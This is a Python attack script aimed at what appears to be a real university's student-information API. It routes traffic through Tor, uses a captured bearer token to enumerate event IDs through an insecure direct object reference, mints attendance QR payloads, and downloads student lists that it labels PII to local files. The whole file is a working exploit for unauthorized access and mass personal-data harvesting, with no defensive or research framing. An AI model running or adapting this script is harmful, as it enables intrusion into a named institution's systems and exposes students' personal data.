#!/usr/bin/env python3
"""
sdp_event_sweep.py — enumerate eventRegisterId space via sdp/detail (IDOR),
then for every live event: mint sdp/generateQRdata, pull sdp/studList (PII),
save sdp/detail. Read-only. Tor/ghost. Resumable.
"""
import json
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
import ghost

ROOT = Path(__file__).parent
TEACH = "https://teach-sisi.num.edu.mn/api"
HITS = ROOT / "sdp_event_hits.jsonl"
RANGE_LO, RANGE_HI = 1, 2000
WORKERS = 8


def main():
    ghost.activate("tor")
    stud = json.load(open(ROOT / "auth_data.json"))
    tok = stud["access_token"]
    sih = stud["sih"]
    staff = json.load(open(ROOT / "staff_hashes.json"))

    lock = threading.Lock()
    done = [0]
    found = [0]
    mints = [0]
    t0 = time.time()

    def worker(_sid):
        sess = ghost.session()
        H = {"Authorization": f"Bearer {tok}"}
        # local id cursor per worker: grab next unclaimed id
        nxt = [RANGE_LO]
        while True:
            with lock:
                eid = nxt[0]
                nxt[0] += 1
            if eid > RANGE_HI:
                return
            try:
                r = sess.get(f"{TEACH}/sdp/detail", params={"eventRegisterId": eid},
                             headers=H, timeout=10)
                b = r.text.strip()
                if r.status_code == 200 and b not in ("null", "[]", ""):
                    with lock:
                        found[0] += 1
                    rec = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"), "eventRegisterId": eid,
                           "detail": b[:2500]}
                    with open(HITS, "a") as f:
                        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
                    nm = ""
                    m = re.search(r'"eventName"\s*:\s*"([^"]{0,60})', b)
                    if m:
                        nm = m.group(1)
                    print(f"🎯 EVENT eid={eid}: {nm}", flush=True)
                    # 1) mint QR (any hash first — hash-driven? then responsible teacher)
                    resp = None
                    for ph in [sih] + [x["privHash"] for x in staff[:0]]:
                        try:
                            q = sess.get(f"{TEACH}/sdp/generateQRdata",
                                         params={"priv_hash": ph, "eventRegisterId": eid},
                                         headers=H, timeout=10)
                            qb = q.text.strip()
                            print(f"    mint(ph={ph[:8]}) -> {q.status_code} {qb[:120]}", flush=True)
                            if q.status_code == 200 and qb not in ("null", "[]", ""):
                                resp = qb
                                with open(ROOT / f"sdp_payload_eid{eid}.json", "w") as f:
                                    f.write(qb)
                                with lock:
                                    mints[0] += 1
                            break  # only first ph if it returns anything useful
                        except Exception:
                            continue
                    # 2) studList (PII)
                    try:
                        sl = sess.get(f"{TEACH}/sdp/studList",
                                      params={"priv_hash": sih, "eventRegisterId": eid},
                                      headers=H, timeout=10)
                        slb = sl.text.strip()
                        print(f"    studList -> {sl.status_code} {slb[:120]}", flush=True)
                        if sl.status_code == 200 and slb not in ("null", "[]", ""):
                            with open(ROOT / f"sdp_studs_eid{eid}.json", "w") as f:
                                f.write(slb)
                    except Exception:
                        pass
            except Exception:
                pass
            with lock:
                done[0] += 1
                if done[0] % 200 == 0:
                    el = time.time() - t0
                    rate = done[0] / el
                    eta = (RANGE_HI - RANGE_LO - done[0]) / rate if rate > 0 else 0
                    print(f"[{time.strftime('%H:%M:%S')}] {done[0]}/{RANGE_HI-RANGE_LO+1} "
                          f"({rate:.1f}/s, ETA {eta/60:.0f}m) events={found[0]} mints={mints[0]}", flush=True)

    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        list(ex.map(worker, range(WORKERS)))

    print(f"DONE: {done[0]} ids, events={found[0]}, mints={mints[0]}", flush=True)


if __name__ == "__main__":
    main()
